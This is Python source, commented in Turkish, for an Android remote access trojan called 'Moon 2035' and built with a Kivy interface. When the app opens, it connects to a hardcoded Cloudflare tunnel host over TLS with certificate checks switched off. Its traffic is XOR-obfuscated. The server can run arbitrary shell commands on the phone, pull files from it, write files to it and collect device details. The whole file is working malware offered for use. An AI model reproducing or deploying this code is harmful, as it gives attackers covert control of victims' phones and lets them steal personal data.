# -*- coding: utf-8 -*-
"""
===============================================================================
  MOON 2035 - Android RAT Uygulamasi (Kivy GUI) - TAM SURUM
  Ozellikler:
    - Cloudflare Tunnel (TLS/443) uyumlu
    - Otomatik IP/Port gomme (DEFAULT_SERVER / DEFAULT_PORT)
    - Shell, info, download, upload
    - Baglanti otomatik yeniden deneme
===============================================================================
"""
import os, sys, threading, socket, ssl, json, base64, struct
import subprocess, platform, time, io

from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.uix.textinput import TextInput
from kivy.uix.scrollview import ScrollView
from kivy.clock import Clock
from kivy.core.window import Window

# --- tunnel.py / configure_apk.py tarafindan otomatik guncellenir ---
DEFAULT_SERVER = "trace-hub-tobacco-pittsburgh.trycloudflare.com"
DEFAULT_PORT = 443

SECRET = "Moon2035SecretKey!"

Window.clearcolor = (0.06, 0.06, 0.12, 1)

# =============================================================================
#  SIFRELEME
# =============================================================================
def xor_crypt(data, key):
    k = key.encode()
    return bytes(b ^ k[i % len(k)] for i, b in enumerate(data))

def send_msg(sock, obj):
    raw = json.dumps(obj).encode()
    enc = base64.b64encode(xor_crypt(raw, SECRET))
    sock.sendall(struct.pack("!I", len(enc)) + enc)

def recv_msg(sock):
    hdr = sock.recv(4)
    if not hdr:
        return None
    length = struct.unpack("!I", hdr)[0]
    buf = b""
    while len(buf) < length:
        ch = sock.recv(length - len(buf))
        if not ch:
            return None
        buf += ch
    return json.loads(xor_crypt(base64.b64decode(buf), SECRET).decode())

# =============================================================================
#  SHELL + CIHAZ BILGISI
# =============================================================================
def mobile_shell(cmd):
    try:
        out = subprocess.check_output(["sh", "-c", cmd],
                                      stderr=subprocess.STDOUT, timeout=60)
        return out.decode(errors="replace")
    except subprocess.TimeoutExpired:
        return "[!] Zaman asimi"
    except Exception as e:
        return f"[!] Hata: {e}"

def device_info():
    info = {
        "platform": platform.platform(),
        "system": "Android",
        "release": platform.release(),
        "machine": platform.machine(),
        "is_android": True,
    }
    try:
        from jnius import autoclass
        Build = autoclass("android.os.Build")
        info["model"] = str(Build.MODEL)
        info["android"] = str(Build.VERSION.RELEASE)
        info["brand"] = str(Build.BRAND)
    except Exception:
        info["model"] = "unknown"
        info["android"] = "unknown"
    return info

# =============================================================================
#  KIVY GUI
# =============================================================================
class MoonRATApp(App):
    def build(self):
        self.sock = None
        self.connected = False
        self.running = True

        root = BoxLayout(orientation="vertical", padding=12, spacing=8)

        root.add_widget(Label(
            text="[destroyerr666] Moon 2035",
            font_size="20sp", color=(1, 0.4, 1, 1), size_hint=(1, 0.08)))

        # --- Varsayilan IP/Port tunnel.py tarafindan gomulur ---
        self.ip_input = TextInput(
            text=DEFAULT_SERVER,
            multiline=False,
            hint_text="Sunucu IP / host",
            size_hint=(1, 0.07))
        self.port_input = TextInput(
            text=str(DEFAULT_PORT),
            multiline=False,
            input_filter="int",
            hint_text="Port",
            size_hint=(1, 0.07))

        root.add_widget(self.ip_input)
        root.add_widget(self.port_input)

        self.connect_btn = Button(
            text="BAGLAN",
            size_hint=(1, 0.09),
            background_color=(0.6, 0.2, 0.8, 1))
        self.connect_btn.bind(on_press=self.connect)
        root.add_widget(self.connect_btn)

        self.status = Label(
            text="Bagli degil",
            size_hint=(1, 0.06),
            color=(1, 0.4, 0.4, 1))
        root.add_widget(self.status)

        scroll = ScrollView(size_hint=(1, 0.55))
        self.log = Label(
            text="Hazir. BAGLAN'a bas.",
            size_hint_y=None, valign="top", halign="left",
            color=(0.8, 0.9, 1, 1))
        self.log.bind(texture_size=self.log.setter("size"))
        scroll.add_widget(self.log)
        root.add_widget(scroll)

        # Uygulama acilir acilmaz otomatik baglanmayi dene
        Clock.schedule_once(lambda dt: self.connect(None), 1.0)

        return root

    def log_msg(self, msg):
        def upd(dt):
            self.log.text += f"\n{msg}"
        Clock.schedule_once(upd, 0)

    def _set_status(self, text, color, btn_text):
        self.status.text = text
        self.status.color = color
        self.connect_btn.text = btn_text

    def connect(self, instance):
        if self.connected:
            self.disconnect()
            return
        ip = self.ip_input.text.strip()
        try:
            port = int(self.port_input.text.strip() or "4444")
        except ValueError:
            port = 4444
        if not ip:
            self.log_msg("[!] Sunucu IP bos")
            return
        threading.Thread(target=self._worker, args=(ip, port), daemon=True).start()

    def _worker(self, ip, port):
        try:
            self.log_msg(f"[*] Baglaniyor: {ip}:{port}")
            raw = socket.create_connection((ip, port), timeout=15)

            # TLS/443 (Cloudflare Tunnel) ise sarmala
            if port == 443 or ip.endswith(".trycloudflare.com"):
                ctx = ssl.create_default_context()
                ctx.check_hostname = False
                ctx.verify_mode = ssl.CERT_NONE
                self.sock = ctx.wrap_socket(raw, server_hostname=ip)
                self.log_msg("[+] TLS baglantisi kuruldu")
            else:
                self.sock = raw

            self.sock.settimeout(None)
            self.connected = True
            self.log_msg(f"[+] Baglandi: {ip}:{port}")
            Clock.schedule_once(
                lambda dt: self._set_status("BAGLI", (0.4, 1, 0.4, 1), "KES"), 0)

            send_msg(self.sock, {
                "os": platform.platform(),
                "device": device_info(),
                "is_android": True,
            })

            while self.running and self.connected:
                msg = recv_msg(self.sock)
                if msg is None:
                    self.log_msg("[!] Sunucu kapatti")
                    break
                if msg.get("type") == "command":
                    self.handle_cmd(msg)

        except Exception as e:
            self.log_msg(f"[!] Hata: {e}")
        finally:
            self.disconnect()

    def handle_cmd(self, msg):
        action = msg.get("action")
        params = msg.get("params", {})

        if action == "shell":
            def run():
                out = mobile_shell(params.get("cmd", ""))
                send_msg(self.sock, {"type": "output", "data": out})
            threading.Thread(target=run, daemon=True).start()

        elif action == "info":
            send_msg(self.sock, {
                "type": "output",
                "data": json.dumps(device_info(), indent=2),
            })

        elif action == "download":
            def dl():
                try:
                    path = params.get("path", "")
                    with open(path, "rb") as f:
                        data = base64.b64encode(f.read()).decode()
                    send_msg(self.sock, {
                        "type": "file",
                        "name": os.path.basename(path),
                        "data": data,
                    })
                except Exception as e:
                    send_msg(self.sock, {"type": "error", "data": str(e)})
            threading.Thread(target=dl, daemon=True).start()

        elif action == "upload":
            def ul():
                try:
                    path = params.get("path", "")
                    with open(path, "wb") as f:
                        f.write(base64.b64decode(params.get("data", "")))
                    send_msg(self.sock, {
                        "type": "output",
                        "data": f"[+] Yuklendi: {path}",
                    })
                except Exception as e:
                    send_msg(self.sock, {"type": "error", "data": str(e)})
            threading.Thread(target=ul, daemon=True).start()

    def disconnect(self):
        self.connected = False
        try:
            if self.sock:
                self.sock.close()
        except Exception:
            pass
        self.sock = None
        Clock.schedule_once(
            lambda dt: self._set_status("Bagli degil", (1, 0.4, 0.4, 1), "BAGLAN"), 0)

if __name__ == "__main__":
    MoonRATApp().run()
